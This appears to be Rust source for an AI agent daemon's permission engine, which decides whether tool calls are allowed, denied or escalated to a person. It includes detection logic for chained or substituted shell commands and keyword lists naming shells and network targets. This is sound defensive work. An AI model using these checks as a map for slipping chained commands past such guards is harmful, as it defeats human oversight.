// SPDX-License-Identifier: Apache-2.0

//! Permission rules engine (proxy-permisos D1): allow/ask/deny decided in the
//! daemon before a request is escalated to the human.
//!
//! - Rules persist as TOML — global in the user config dir
//!   (`permissions.toml`) and per project in `.meltemi/permissions.toml`. The
//!   scope is *derived from the file*, never written in it. A rule of one
//!   session is written nowhere (see [`crate::governance`]).
//! - Loading is tolerant: a whole-file parse error, or a single malformed
//!   entry, is reported as a diagnostic and the remaining valid rules still
//!   apply (the engine never falls over).
//! - Evaluation precedence: project rules over global, and `deny` over `allow`
//!   on a tie. With no rule applicable the request escalates (`ask`).
//! - A rule never grants an option the agent did not offer — it only decides
//!   among the offered options (enforced by the ACP bridge, task 1.3).
//! - Paths are compared resolved, and an `allow` prefix ends where a word or a
//!   name ends (permisos-sin-ruido D2; see [`crate::tree`]).

use std::path::Path;

use serde::Deserialize;
use serde_json::Value;

use meltemi_proto::{PermissionRule, PermissionRuleEffect, PermissionRuleScope};

use crate::tree::{Located, SessionTree, text_is_suspect};

/// The facts extracted from an ACP tool call, matched against rules.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct RequestFacts {
    /// The tool/operation kind (ACP `toolCall.kind`).
    pub tool: Option<String>,
    /// The command being run, when the tool call carries one.
    pub command: Option<String>,
    /// The affected path, when the tool call carries one.
    pub path: Option<String>,
    /// The other paths it names. A call that touches two files is granted for
    /// both or for neither.
    pub more_paths: Vec<String>,
    /// What else its arguments say, as text: not paths the engine knows to be
    /// paths, and so never a reason to grant. They are read for one thing, which
    /// is whether one of them names a file that says what is granted.
    pub mentions: Vec<String>,
    /// What the call says, when it carries the mark of a tool that only
    /// organises the agent's own work (`_meta.meltemi.internal`). `None`
    /// without the mark.
    ///
    /// The mark is a claim of whoever wrote the request, and the facts only
    /// repeat it: whose word is taken, and for what, is decided where the
    /// session is known ([`crate::governance`]).
    pub internal: Option<Internal>,
}

/// What a call marked as internal says besides the mark
/// (herramientas-internas-del-agente D1, D4).
///
/// Every other reading of a call looks for a reason to ask and treats what it
/// cannot read as nothing. This one is read to grant, so it is the other way
/// round: what cannot be read, or reads as more than a name, is a no.
///
/// It is defence in depth and not what makes a tool internal. That is the
/// closed list of the adapter that marks the call, which knows the tool and its
/// arguments; the daemon knows no tool, and only refuses what could not be one.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Internal {
    /// Whether the call describes itself and all of it is words: a kind that
    /// is `other` as it arrived, a title, arguments that are a flat list of
    /// texts, numbers and yes-or-no under names that tell of no command, path
    /// or address, and nothing else — no place, nothing shown, no result.
    pub plain: bool,
    /// The title, as it arrived. A person who refused a tool by this name is
    /// not answered for (see [`crate::governance`]).
    pub title: Option<String>,
    /// Every word of the title and of the arguments, to be looked for in the
    /// tree: a name with no folder is still a file where the agent works.
    pub names: Vec<String>,
}

/// How many other texts of a call are kept, and how long each may be. Past
/// either the call is not read further: nothing is granted for what was left
/// out, and what is looked for is a name, which is short.
const MOST_MENTIONS: usize = 128;
const LONGEST_MENTION: usize = 8192;

impl RequestFacts {
    /// Extracts the matchable facts from a forwarded ACP tool call value.
    /// The shape is owned by the ACP contract; we read best-effort and treat
    /// anything absent as "no fact on that dimension".
    ///
    /// Everything the call carries counts, not only what it calls itself: one
    /// that says `edit` and brings a command is a command, and the file of a
    /// `diff` is touched whatever `locations` lists.
    pub fn from_tool_call(tool_call: &Value) -> Self {
        let str_at = |v: &Value, key: &str| {
            v.get(key)
                .and_then(Value::as_str)
                .map(|s| s.to_string())
                .filter(|s| !s.is_empty())
        };
        // A title that happens to read like a kind is not one: without a kind
        // the protocol says a call is `other`. Nor is one that reads like what
        // the ledger says decided a request nobody was asked about: a rule
        // made from it would be logged as the daemon's own grant.
        let tool = str_at(tool_call, "kind").or_else(|| {
            str_at(tool_call, "title").map(|title| {
                if KINDS.contains(&title.as_str()) || crate::governance::is_provenance(&title) {
                    "other".to_string()
                } else {
                    title
                }
            })
        });
        let raw_input = tool_call.get("rawInput");
        let named_in = |list: &str| {
            tool_call
                .get(list)
                .and_then(Value::as_array)
                .into_iter()
                .flatten()
                .filter_map(|item| str_at(item, "path"))
        };
        let mut paths: Vec<String> = Vec::new();
        for named in named_in("locations") {
            if !paths.contains(&named) {
                paths.push(named);
            }
        }
        // The arguments name the same file in the agent's own words, often
        // relative to where it works, and `locations` says where that is.
        let located = paths.clone();
        for said in PATH_ARGUMENTS
            .iter()
            .filter_map(|key| raw_input.and_then(|input| str_at(input, key)))
            .chain(
                raw_input
                    .and_then(|input| input.get("paths")?.as_array())
                    .into_iter()
                    .flatten()
                    .filter_map(|path| path.as_str().map(str::to_string)),
            )
            .chain(named_in("content"))
        {
            if !paths.contains(&said) && !located.iter().any(|path| says_the_same(path, &said)) {
                paths.push(said);
            }
        }
        let mut mentions = Vec::new();
        if let Some(input) = raw_input {
            texts_of(input, 0, &mut mentions);
        }
        mentions.retain(|text| !paths.contains(text));
        let mut paths = paths.into_iter();
        Self {
            tool,
            command: raw_input.and_then(command_in),
            path: paths.next(),
            more_paths: paths.collect(),
            mentions,
            internal: Internal::of(tool_call),
        }
    }

    /// Whether nobody said what kind of call it is: the protocol's `other`, no
    /// kind at all, or a name that is not one of its kinds.
    #[must_use]
    pub fn is_unclassified(&self) -> bool {
        self.tool
            .as_deref()
            .is_none_or(|tool| tool == "other" || !KINDS.contains(&tool))
    }

    /// Whether it acts on files by the kind it declares, whatever verb its
    /// arguments bring: an editor that names its verb `command` still writes
    /// the file it names.
    #[must_use]
    pub fn acts_on_files(&self) -> bool {
        matches!(self.tool.as_deref(), Some("edit" | "delete" | "move"))
    }

    /// Every path the call names.
    pub fn paths(&self) -> impl Iterator<Item = &str> {
        self.path.iter().chain(&self.more_paths).map(String::as_str)
    }

    /// Whether an approved request acts **outside** the worktree — a command
    /// execution or a network/fetch operation — and is therefore irreversible
    /// by a worktree restore (checkpoints-rollback D3). File edits (in-tree)
    /// are reversible and return `false`. Conservative: any carried command, or
    /// an execute/fetch-flavored tool kind, counts as out-of-tree.
    #[must_use]
    pub fn is_out_of_tree(&self) -> bool {
        if self.command.is_some() {
            return true;
        }
        let kind = self.tool.as_deref().unwrap_or("").to_ascii_lowercase();
        ["execute", "command", "shell", "run", "fetch", "network"]
            .iter()
            .any(|needle| kind.contains(needle))
    }

    /// A short human description of the out-of-tree operation, for the honest
    /// scope listing (empty when the request is in-tree).
    #[must_use]
    pub fn out_of_tree_summary(&self) -> Option<String> {
        if !self.is_out_of_tree() {
            return None;
        }
        Some(match &self.command {
            Some(cmd) => format!("ran command: {cmd}"),
            None => format!(
                "out-of-tree operation: {}",
                self.tool.as_deref().unwrap_or("unknown")
            ),
        })
    }
}

/// The kinds the protocol has for a tool.
const KINDS: &[&str] = &[
    "read",
    "edit",
    "delete",
    "move",
    "search",
    "execute",
    "think",
    "fetch",
    "switch_mode",
    "other",
];

/// The kinds that act on files and nothing else. One that brings a command is
/// not what it says.
const FILE_KINDS: &[&str] = &["read", "search", "edit", "delete", "move"];

/// The arguments agents name a file with.
const PATH_ARGUMENTS: &[&str] = &[
    "path",
    "file_path",
    "filePath",
    "notebook_path",
    "old_path",
    "new_path",
    "move_path",
    "source_path",
    "destination_path",
    "destination",
];

/// The arguments agents put what they write or say in. What a file is made to
/// hold is not where the call acts: a page of documentation may name the rules
/// file without anybody touching it.
const CONTENT_ARGUMENTS: &[&str] = &[
    "content",
    "contents",
    "text",
    "new_text",
    "old_text",
    "new_string",
    "old_string",
    "new_str",
    "old_str",
    "new_source",
    "code_edit",
    "patch",
    "diff",
    "description",
    "prompt",
    "query",
    "pattern",
];

/// Every text a call's arguments hold, at any depth, but for what it writes or
/// says, up to a count and a depth no honest call reaches.
fn texts_of(value: &Value, depth: usize, found: &mut Vec<String>) {
    if depth > 8 || found.len() >= MOST_MENTIONS {
        return;
    }
    match value {
        Value::String(text) if !text.is_empty() && text.len() <= LONGEST_MENTION => {
            if !found.contains(text) {
                found.push(text.clone());
            }
        }
        Value::Array(items) => {
            for item in items {
                texts_of(item, depth + 1, found);
            }
        }
        Value::Object(fields) => {
            for (name, item) in fields {
                if !CONTENT_ARGUMENTS.contains(&name.as_str()) {
                    texts_of(item, depth + 1, found);
                }
            }
        }
        _ => {}
    }
}

/// The arguments agents name a command with.
const COMMAND_ARGUMENTS: &[&str] = &["command", "cmd", "script"];

/// The command a call carries, however it spells it: text, a list of words, or a
/// program beside its arguments. One in a shape nobody knows is still a command,
/// and no rule will match its text.
fn command_in(input: &Value) -> Option<String> {
    let said = COMMAND_ARGUMENTS
        .iter()
        .find_map(|key| input.get(*key).filter(|value| !value.is_null()))?;
    let words = |value: &Value| -> Option<String> {
        let words: Option<Vec<&str>> = value.as_array()?.iter().map(Value::as_str).collect();
        Some(words?.join(" "))
    };
    let command = match said {
        Value::String(text) => text.clone(),
        other => words(other).unwrap_or_else(|| other.to_string()),
    };
    let arguments = input
        .get("args")
        .filter(|args| args.as_array().is_some_and(|args| !args.is_empty()))
        .map(|args| words(args).unwrap_or_else(|| args.to_string()));
    let whole = match arguments {
        Some(arguments) => format!("{command} {arguments}"),
        None => command,
    };
    (!whole.is_empty()).then_some(whole)
}

impl Internal {
    /// Reads the mark and, with it, the whole call. `None` without the mark.
    ///
    /// Only the boolean `true` is the mark, and only where an adapter writes
    /// it: on the call, under Meltemi's own key of the protocol's `_meta`. A
    /// text that says "true", a number, or the same name anywhere else is not.
    ///
    /// What is read is the call as the daemon holds it, after the protocol's
    /// own types read it from the agent. What those dropped on the way — a
    /// field they could not read whole — is not here to be seen.
    fn of(tool_call: &Value) -> Option<Self> {
        if tool_call.pointer("/_meta/meltemi/internal") != Some(&Value::Bool(true)) {
            return None;
        }
        let absent = |field: &str| matches!(tool_call.get(field), None | Some(Value::Null));
        let title = tool_call
            .get("title")
            .and_then(Value::as_str)
            .filter(|title| !title.is_empty())
            .map(str::to_string);
        let mut texts: Vec<&str> = Vec::new();
        // The kind is `other` as it arrived. A call that gives none, or one the
        // protocol's types could not read, has not said what it is; and one
        // that says it reads, writes, runs or fetches is that.
        let mut plain = tool_call.get("kind").and_then(Value::as_str) == Some("other");
        // It describes itself: an update that only refers to a call announced
        // earlier says nothing here, and that call is not looked up.
        match &title {
            Some(title) => texts.push(title),
            None => plain = false,
        }
        // Nothing it acts on, shows or has produced. Not even an empty list:
        // that is what is left of one whose items could not be read.
        plain &= absent("locations") && absent("content") && absent("rawOutput");
        // The arguments are a flat list under plain names. A list or a table
        // as a value is a shape nobody can say the meaning of from here.
        match tool_call.get("rawInput") {
            Some(Value::Object(fields)) => {
                for (name, value) in fields {
                    plain &= is_words(name) && !tells_of_a_target(name);
                    match value {
                        Value::String(text) => texts.push(text),
                        Value::Number(_) | Value::Bool(_) => {}
                        Value::Null | Value::Array(_) | Value::Object(_) => plain = false,
                    }
                }
            }
            _ => plain = false,
        }
        plain &= texts.len() <= MOST_MENTIONS
            && texts
                .iter()
                .all(|text| text.len() <= LONGEST_MENTION && is_words(text));
        let mut names: Vec<String> = Vec::new();
        if plain {
            for word in texts.iter().flat_map(|text| words_in(text)) {
                if !names.iter().any(|known| known == word) {
                    names.push(word.to_string());
                }
            }
        }
        Some(Self {
            plain,
            title,
            names,
        })
    }
}

/// What agents call the arguments that hold a command, a place or an address:
/// a name that contains one of these, in any case and with or without its
/// separators (`filePath`, `file_path`, `output-file`, `workdir`, `cmdline`).
///
/// Defence in depth, kept in this one place with [`TELLING_NAMES`]. It is not
/// what makes a tool internal: the adapter's closed list is, and it knows each
/// tool's arguments by name. This only refuses a marked call whose arguments
/// are named like something that acts, and it errs on the side of asking: a
/// name that merely contains one of these (`report`, `direction`) asks too.
const TELLING_STEMS: &[&str] = &[
    "path", "file", "dir", "folder", "command", "cmd", "script", "shell", "exec", "program",
    "binary", "arg", "cwd", "url", "uri", "host", "server", "port", "address", "endpoint",
    "domain",
];

/// The same, for the names too short or too common to look for inside others.
const TELLING_NAMES: &[&str] = &[
    "destination",
    "dest",
    "dst",
    "source",
    "src",
    "target",
    "output",
    "input",
    "from",
    "to",
    "drive",
    "run",
    "bash",
    "sh",
    "pwsh",
    "powershell",
    "code",
    "pid",
    "signal",
    "ip",
    "service",
    "socket",
    "pipe",
];

/// Whether an argument is named the way agents name a command, a path or an
/// address, in the singular or the plural.
fn tells_of_a_target(argument: &str) -> bool {
    let bare = |name: &str| -> String {
        name.chars()
            .filter(|c| !matches!(c, '_' | '-'))
            .flat_map(char::to_lowercase)
            .collect()
    };
    let argument = bare(argument);
    let singular = argument.strip_suffix('s').unwrap_or(&argument);
    TELLING_STEMS.iter().any(|stem| argument.contains(stem))
        || PATH_ARGUMENTS
            .iter()
            .chain(COMMAND_ARGUMENTS)
            .chain(TELLING_NAMES)
            .any(|known| {
                let known = bare(known);
                known == argument || known == singular
            })
}

/// The separators [`is_words`] lets a text be a list by.
const WORD_SEPARATORS: [char; 4] = [' ', ',', '+', ':'];

/// Every word of a text [`is_words`] let through: what stands between its
/// separators, each to be looked for on its own. `LICENSE Makefile`,
/// `+LICENSE` and `HEAD:LICENSE` all name the file.
fn words_in(text: &str) -> impl Iterator<Item = &str> {
    text.split(WORD_SEPARATORS).filter(|word| !word.is_empty())
}

/// Whether a text is words and nothing that could be taken for a place, a
/// command line or an address: names, lists of names, and a name qualified by
/// another (`select:Read,Edit`, `+slack send`, `max_results`).
///
/// It is a list of what is let through and not of what is refused, so a
/// spelling nobody thought of asks. A name is letters, digits, `_` and `-`,
/// and does not begin with `-`, which is how an option of a command begins.
/// Names are set apart by blanks and commas, and one may carry a `+` before
/// it. No `/`, `\\`, `.`, `~`, `$`, `%` or quote, so no path, no host with its
/// domain, no number of a machine and no variable. A colon joins two names:
/// after a single letter it is a disk, before a digit a port, and doubled or
/// at either end an address or nothing, and none of those is let through.
///
/// What it cannot tell is one word from another: `shell:startup` reads like
/// `select:Read`, and `delete` like any verb. Those are told apart where the
/// tool is known, which is the adapter and never here.
fn is_words(text: &str) -> bool {
    let name = |name: &str| {
        !name.is_empty()
            && !name.starts_with('-')
            && name
                .chars()
                .all(|c| c.is_alphanumeric() || matches!(c, '_' | '-'))
    };
    text.split([' ', ','])
        .filter(|word| !word.is_empty())
        .all(|word| {
            let word = word.strip_prefix('+').unwrap_or(word);
            match word.split_once(':') {
                None => name(word),
                Some((first, second)) => {
                    name(first)
                        && first.chars().count() > 1
                        && name(second)
                        && !second.starts_with(|c: char| c.is_numeric())
                }
            }
        })
}

/// Whether a relative path is the tail of one that says where it is.
fn says_the_same(located: &str, said: &str) -> bool {
    let said: std::path::PathBuf = Path::new(said)
        .components()
        .filter(|part| *part != std::path::Component::CurDir)
        .collect();
    !said.is_absolute() && Path::new(located).ends_with(&said)
}

/// A request with its paths located in the session's tree: what rules and modes
/// are decided on.
#[derive(Debug)]
pub struct Asked<'a> {
    /// What the tool call says it is.
    pub facts: &'a RequestFacts,
    /// Where each of its paths is, in the order of [`RequestFacts::paths`].
    /// `None` for one that could not be located.
    pub places: Vec<Option<Located>>,
    /// For each path that could not be located, where a tool would find it
    /// ([`SessionTree::guess`]). A reading and not a fact: it is a reason to
    /// refuse and never one to grant, so nothing is contained for being here.
    pub guessed: Vec<Option<Located>>,
    /// Whether one of its paths governs by its own name, and not only for what
    /// the folder holds.
    names_what_governs: bool,
    /// Whether something else it says names a file that says what is granted.
    mentions_what_is_sealed: bool,
    tree: &'a SessionTree,
}

impl<'a> Asked<'a> {
    /// Locates everything the request names.
    #[must_use]
    pub fn new(facts: &'a RequestFacts, tree: &'a SessionTree) -> Self {
        let places: Vec<Option<Located>> = facts.paths().map(|path| tree.locate(path)).collect();
        let guessed = facts
            .paths()
            .zip(&places)
            .map(|(path, place)| match place {
                Some(_) => None,
                None => tree.guess(path),
            })
            .collect();
        let mut asked = Self {
            facts,
            places,
            guessed,
            names_what_governs: false,
            mentions_what_is_sealed: false,
            tree,
        };
        asked.names_what_governs = asked.any(|place| place.governs);
        // What writes to a folder writes to everything in it. A command says
        // what it does in its own text: the folder it names is where it runs.
        // A call that declares it acts on files is not a command for bringing a
        // verb, and the folder it names is the one it takes.
        if !asked.only_reads() && (facts.command.is_none() || facts.acts_on_files()) {
            for place in asked
                .places
                .iter_mut()
                .chain(asked.guessed.iter_mut())
                .flatten()
            {
                let (governs, sealed) = tree.carries(place);
                place.governs |= governs;
                place.sealed |= sealed;
            }
        }
        asked.mentions_what_is_sealed = !asked.only_reads()
            && facts
                .mentions
                .iter()
                .any(|text| tree.names_what_is_sealed(text));
        asked
    }

    /// Whether it writes, or may write, one of the files that say what is
    /// granted: by a path it names, wherever a tool would find that path, or by
    /// anything else it says.
    #[must_use]
    pub fn reaches_what_is_sealed(&self) -> bool {
        !self.only_reads() && (self.any(|place| place.sealed) || self.mentions_what_is_sealed)
    }

    /// Whether every path it names is somewhere a tool would find it. One that
    /// is not is a path nobody can say anything about: not that it is outside
    /// what a person denied, not that it is not a file that says what is
    /// granted.
    #[must_use]
    pub fn placed(&self) -> bool {
        self.places
            .iter()
            .zip(&self.guessed)
            .all(|(place, guess)| place.is_some() || guess.is_some())
    }

    /// Whether it only reads: the kinds whose effect is knowing something.
    #[must_use]
    pub fn only_reads(&self) -> bool {
        self.facts.command.is_none()
            && matches!(self.facts.tool.as_deref(), Some("read" | "search"))
    }

    /// Whether it writes files, by the kind it declares.
    #[must_use]
    pub fn writes_files(&self) -> bool {
        self.facts.command.is_none()
            && matches!(self.facts.tool.as_deref(), Some("edit" | "delete" | "move"))
    }

    /// Whether a person has to be told that it changes what the agent may do.
    /// Of a tool nobody classified that is said for the file it names and not
    /// for a folder: most only look.
    #[must_use]
    pub fn touches_what_governs(&self) -> bool {
        !self.only_reads()
            && if self.facts.acts_on_files() {
                self.any(|place| place.governs)
            } else {
                self.names_what_governs
            }
    }

    /// Whether the call is, as far as anybody can tell, what its mark says: a
    /// tool of the agent's own that names no place, no command and no address
    /// (herramientas-internas-del-agente D1, D4).
    ///
    /// It is the one fact here that grants for what a call does *not* bring,
    /// so everything nobody can tell is a no: a command or a path in any
    /// spelling the engine reads, a call that does not describe itself, an
    /// argument it could not read, a tree that is nowhere, and a word that is
    /// the name of something in the tree. A call that fails it is decided as
    /// what it brings, as if it carried no mark.
    ///
    /// Whose mark it is, is not asked here: [`crate::governance`] knows who
    /// pilots the session.
    #[must_use]
    pub fn only_organises(&self) -> bool {
        let Some(internal) = &self.facts.internal else {
            return false;
        };
        internal.plain
            && self.facts.command.is_none()
            && self.places.is_empty()
            && self.tree.is_somewhere()
            && !self.tree.holds_any(&internal.names)
    }

    /// Whether every path is located and inside the tree. A request that names
    /// none is not: nothing can be asserted about it.
    #[must_use]
    pub fn contained(&self) -> bool {
        !self.places.is_empty()
            && self
                .places
                .iter()
                .all(|place| place.as_ref().is_some_and(|place| place.inside))
    }

    /// Whether any path satisfies `fact`, where it is or where a tool would
    /// find it. Every caller asks this to refuse or to warn.
    pub fn any(&self, fact: impl Fn(&Located) -> bool) -> bool {
        self.places.iter().chain(&self.guessed).flatten().any(fact)
    }
}

/// The engine's verdict for a request.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RuleDecision {
    /// A rule grants the request (the winning rule, for provenance).
    Allow(PermissionRule),
    /// A rule refuses the request (the winning rule, for provenance).
    Deny(PermissionRule),
    /// No rule applies: escalate to the human.
    Ask,
}

/// A loaded rule set with any parse/validation diagnostics.
#[derive(Debug, Clone, Default)]
pub struct RuleSet {
    /// The rules that govern, global first then project (order within a scope
    /// is the file order); precedence is decided at evaluation, not by
    /// position.
    pub rules: Vec<PermissionRule>,
    /// Human-readable diagnostics for entries that were skipped.
    pub diagnostics: Vec<String>,
    /// The `allow` rules of the project's file that nobody accepted on this
    /// machine (reglas-de-un-repositorio-ajeno D1). They govern nothing: they
    /// are kept to say what they would have granted, and are never evaluated.
    pub waiting: Vec<PermissionRule>,
}

impl RuleSet {
    /// A rule set that denies every request (used by `explore`, which must
    /// never let the agent write).
    #[must_use]
    pub fn deny_all() -> Self {
        Self {
            rules: vec![bare_rule(PermissionRuleEffect::Deny)],
            ..Self::default()
        }
    }

    /// A rule set that allows writes under one path prefix and leaves
    /// everything else to escalate.
    ///
    #[must_use]
    pub fn allow_writes_under(prefix: &str) -> Self {
        Self {
            rules: vec![PermissionRule {
                effect: PermissionRuleEffect::Allow,
                tool: None,
                exact: false,
                command_prefix: None,
                path_prefix: Some(prefix.to_string()),
                scope: PermissionRuleScope::Project,
            }],
            ..Self::default()
        }
    }

    /// Evaluates a request: project over global, `deny` over `allow` on a tie,
    /// else `ask`. What waits for a person's acceptance is not read.
    #[must_use]
    pub fn evaluate(&self, asked: &Asked<'_>) -> RuleDecision {
        let matching: Vec<&PermissionRule> = self
            .rules
            .iter()
            .filter(|r| rule_matches(r, asked))
            .collect();
        if matching.is_empty() {
            return RuleDecision::Ask;
        }
        // Project scope takes precedence over global entirely.
        let scope = if matching
            .iter()
            .any(|r| r.scope == PermissionRuleScope::Project)
        {
            PermissionRuleScope::Project
        } else {
            PermissionRuleScope::Global
        };
        let in_scope = matching.into_iter().filter(|r| r.scope == scope);
        // `deny` wins the tie within the winning scope.
        let mut first_allow: Option<&PermissionRule> = None;
        for rule in in_scope {
            match rule.effect {
                PermissionRuleEffect::Deny => return RuleDecision::Deny(rule.clone()),
                PermissionRuleEffect::Allow => {
                    if first_allow.is_none() {
                        first_allow = Some(rule);
                    }
                }
            }
        }
        RuleDecision::Allow(
            first_allow
                .expect("a non-empty scope has an allow if no deny")
                .clone(),
        )
    }
}

/// A bare rule (no matchers) of the given effect, at project scope — matches
/// every request.
fn bare_rule(effect: PermissionRuleEffect) -> PermissionRule {
    PermissionRule {
        effect,
        tool: None,
        command_prefix: None,
        exact: false,
        path_prefix: None,
        scope: PermissionRuleScope::Project,
    }
}

/// Whether what follows a command prefix chains, redirects or substitutes
/// another command: `;`, `&`, `|`, a backtick, a parenthesis — `$(…)`, and the
/// bare `(…)` that PowerShell runs in an argument — `>`, `<` or a line break.
/// Deliberately not a shell parser — a parser that misreads one shell allows;
/// this only ever sends a request back to the human.
pub(crate) fn chains_another(rest: &str) -> bool {
    rest.chars().any(|c| {
        matches!(
            c,
            ';' | '&' | '|' | '`' | '(' | ')' | '>' | '<' | '\n' | '\r'
        )
    })
}

/// Where each command of a line begins: the line itself, and what follows every
/// character that ends one command and starts another, without the blanks
/// before it.
fn links_of(command: &str) -> impl Iterator<Item = &str> {
    command
        .split([';', '&', '|', '`', '(', ')', '\n', '\r'])
        .map(str::trim_start)
        .filter(|link| !link.is_empty())
}

/// Whether a rule matches a request. Matchers are ANDed; an omitted matcher
/// matches anything on that dimension (a rule with no matcher matches all).
///
/// An `allow` is held to more than its text: its prefixes end where a word or a
/// name ends, a command chained after the prefix is another command
/// ([`chains_another`]), an exact one takes no more words, every path has to
/// satisfy it, and a file that governs the agent is reached only by a rule that
/// names it. A rule about files does not grant a command that comes with them.
/// A `deny` keeps its whole reach — one path under its prefix is enough.
#[must_use]
pub fn rule_matches(rule: &PermissionRule, asked: &Asked<'_>) -> bool {
    let allows = matches!(rule.effect, PermissionRuleEffect::Allow);
    if let Some(tool) = &rule.tool
        && asked.facts.tool.as_deref() != Some(tool.as_str())
        // A command is a command, whatever the call says it is: who denied
        // commands denied this one. Not so a call that declares it acts on
        // files and names its verb `command`: that one is what it says.
        && !(!allows
            && tool == "execute"
            && asked.facts.command.is_some()
            && !asked
                .facts
                .tool
                .as_deref()
                .is_some_and(|kind| FILE_KINDS.contains(&kind)))
        // And who denied what is done to the files of a folder denied it to a
        // tool nobody classified that names one of them: what such a tool does
        // there is not known, and a `deny` only ever refuses more.
        && !(!allows
            && rule.path_prefix.is_some()
            && FILE_KINDS.contains(&tool.as_str())
            && asked.facts.is_unclassified())
    {
        return false;
    }
    if let Some(prefix) = &rule.command_prefix {
        let command = asked.facts.command.as_deref();
        // A `deny` is tried where each command of the line begins: chained,
        // piped or after a blank, it is still the command a person refused. It
        // is not a reading of the shell, and it only ever refuses more.
        if !allows {
            let refused = command.is_some_and(|command| {
                command.starts_with(prefix.as_str())
                    || links_of(command).any(|link| link.starts_with(prefix.as_str()))
            });
            return refused
                && rule
                    .path_prefix
                    .as_deref()
                    .is_none_or(|prefix| deny_reaches_a_path(prefix, asked));
        }
        let Some(rest) = command.and_then(|command| command.strip_prefix(prefix.as_str())) else {
            return false;
        };
        // An allow by prefix allows that command, not another one chained,
        // piped or substituted after it; a deny still reaches all of them
        // (adaptadores-con-rawinput design D4).
        if allows
            && (chains_another(rest)
                || !starts_a_word(prefix, rest)
                || (rule.exact && !rest.trim().is_empty()))
        {
            return false;
        }
    } else if allows && asked.facts.command.is_some() {
        let about_files = rule.path_prefix.is_some()
            || rule
                .tool
                .as_deref()
                .is_some_and(|tool| FILE_KINDS.contains(&tool));
        if about_files {
            return false;
        }
    }
    if allows {
        allow_reaches_paths(rule.path_prefix.as_deref(), asked)
    } else {
        rule.path_prefix
            .as_deref()
            .is_none_or(|prefix| deny_reaches_a_path(prefix, asked))
    }
}

/// Whether what follows a command prefix starts another word: `npm run test`
/// allows its own arguments and not `npm run test-deploy`.
fn starts_a_word(prefix: &str, rest: &str) -> bool {
    rest.is_empty()
        || rest.starts_with(char::is_whitespace)
        || prefix.ends_with(char::is_whitespace)
}

/// Whether an `allow` reaches every path of the request.
fn allow_reaches_paths(prefix: Option<&str>, asked: &Asked<'_>) -> bool {
    let reads = asked.only_reads();
    let Some(prefix) = prefix else {
        // The rule says nothing about paths, so it opens nothing that governs.
        // A path nobody could locate is read by its text, which only refuses,
        // and a write that does not say where is a write that may be there.
        if asked.writes_files() && asked.places.is_empty() {
            return false;
        }
        return reads
            || asked
                .facts
                .paths()
                .zip(&asked.places)
                .all(|(text, place)| match place {
                    Some(place) => !place.governs,
                    None => !text_is_suspect(text),
                });
    };
    let Some(prefix) = asked.tree.locate_prefix(prefix) else {
        return false;
    };
    !asked.places.is_empty()
        && asked.places.iter().all(|place| {
            place.as_ref().is_some_and(|place| {
                place.real.starts_with(&prefix.real) && (reads || !place.governs || prefix.governs)
            })
        })
}

/// Whether a `deny` reaches any path of the request: as it was written, with its
/// `..` followed over the text — which is what a tool does before it opens the
/// file, and all there is of a path nobody could locate — or as it resolves.
fn deny_reaches_a_path(prefix: &str, asked: &Asked<'_>) -> bool {
    let resolved = asked.tree.locate_prefix(prefix);
    let written = asked.tree.as_written(prefix);
    // One that ends in a separator names a folder, and `secrets/` is not
    // `secrets-public`. Without it the prefix is what it says: a beginning.
    let folder = prefix.ends_with(['/', '\\']);
    let begins = |path: &Path, prefix: &Path| {
        let (path, prefix) = (spelled(path), spelled(prefix));
        if folder {
            Path::new(&path).starts_with(&prefix)
        } else {
            path.starts_with(&prefix)
        }
    };
    asked
        .facts
        .paths()
        .zip(asked.places.iter().zip(&asked.guessed))
        .any(|(text, (place, guess))| {
            text.starts_with(prefix)
                || begins(&asked.tree.as_written(text), &written)
                || matches!((place.as_ref().or(guess.as_ref()), &resolved),
                    (Some(place), Some(prefix)) if begins(&place.real, &prefix.real))
        })
}

/// A path as text, in one case where the file system ignores it.
fn spelled(path: &Path) -> String {
    let text = path.display().to_string();
    if cfg!(any(windows, target_os = "macos")) {
        text.to_lowercase()
    } else {
        text
    }
}

/// The TOML shape of one rule entry. The scope is derived from the file, so it
/// is not part of the on-disk form. `effect` is parsed as a string and
/// validated, so a bad value skips one entry instead of failing the file.
#[derive(Debug, Deserialize)]
struct RawRule {
    effect: String,
    #[serde(default)]
    tool: Option<String>,
    #[serde(default, rename = "command-prefix")]
    command_prefix: Option<String>,
    #[serde(default)]
    exact: bool,
    #[serde(default, rename = "path-prefix")]
    path_prefix: Option<String>,
}

#[derive(Debug, Default, Deserialize)]
struct RawRules {
    #[serde(default)]
    rule: Vec<RawRule>,
}

/// Loads the rules from the global config dir and the optional project root,
/// collecting diagnostics for anything skipped.
///
/// Of the project's file, its `deny` rules govern, and of its `allow` rules
/// only those a person accepted on this machine; the others are kept apart, in
/// [`RuleSet::waiting`] (reglas-de-un-repositorio-ajeno D1). Every flow that
/// opens a session loads its rules here, so none can read them otherwise.
pub fn load_rules(config_dir: &Path, project_root: Option<&Path>) -> RuleSet {
    let mut set = RuleSet::default();
    load_file(
        &config_dir.join("permissions.toml"),
        PermissionRuleScope::Global,
        &mut set,
    );
    if let Some(root) = project_root {
        let project = project_rules(root);
        set.diagnostics.extend(project.diagnostics);
        let acceptance = crate::accepted_rules::read(config_dir, root);
        set.diagnostics
            .extend(acceptance.diagnostics.iter().cloned());
        for rule in project.rules {
            match rule.effect {
                PermissionRuleEffect::Allow if !acceptance.accepts(&rule) => {
                    set.waiting.push(rule);
                }
                _ => set.rules.push(rule),
            }
        }
    }
    set
}

/// Every rule of a project's own file, as it says them, accepted or not.
#[must_use]
pub fn project_rules(root: &Path) -> RuleSet {
    let mut set = RuleSet::default();
    load_file(
        &root.join(".meltemi").join("permissions.toml"),
        PermissionRuleScope::Project,
        &mut set,
    );
    set
}

fn load_file(path: &Path, scope: PermissionRuleScope, set: &mut RuleSet) {
    let Ok(contents) = std::fs::read_to_string(path) else {
        return; // absent file is not an error
    };
    let raw: RawRules = match toml::from_str(&contents) {
        Ok(raw) => raw,
        Err(e) => {
            set.diagnostics
                .push(format!("{}: malformed rules file: {e}", path.display()));
            return;
        }
    };
    for (index, raw_rule) in raw.rule.into_iter().enumerate() {
        match convert_rule(raw_rule, scope) {
            Ok(rule) => set.rules.push(rule),
            Err(reason) => set.diagnostics.push(format!(
                "{} rule #{}: {reason}; skipped",
                path.display(),
                index + 1
            )),
        }
    }
}

fn convert_rule(raw: RawRule, scope: PermissionRuleScope) -> Result<PermissionRule, String> {
    let effect = match raw.effect.as_str() {
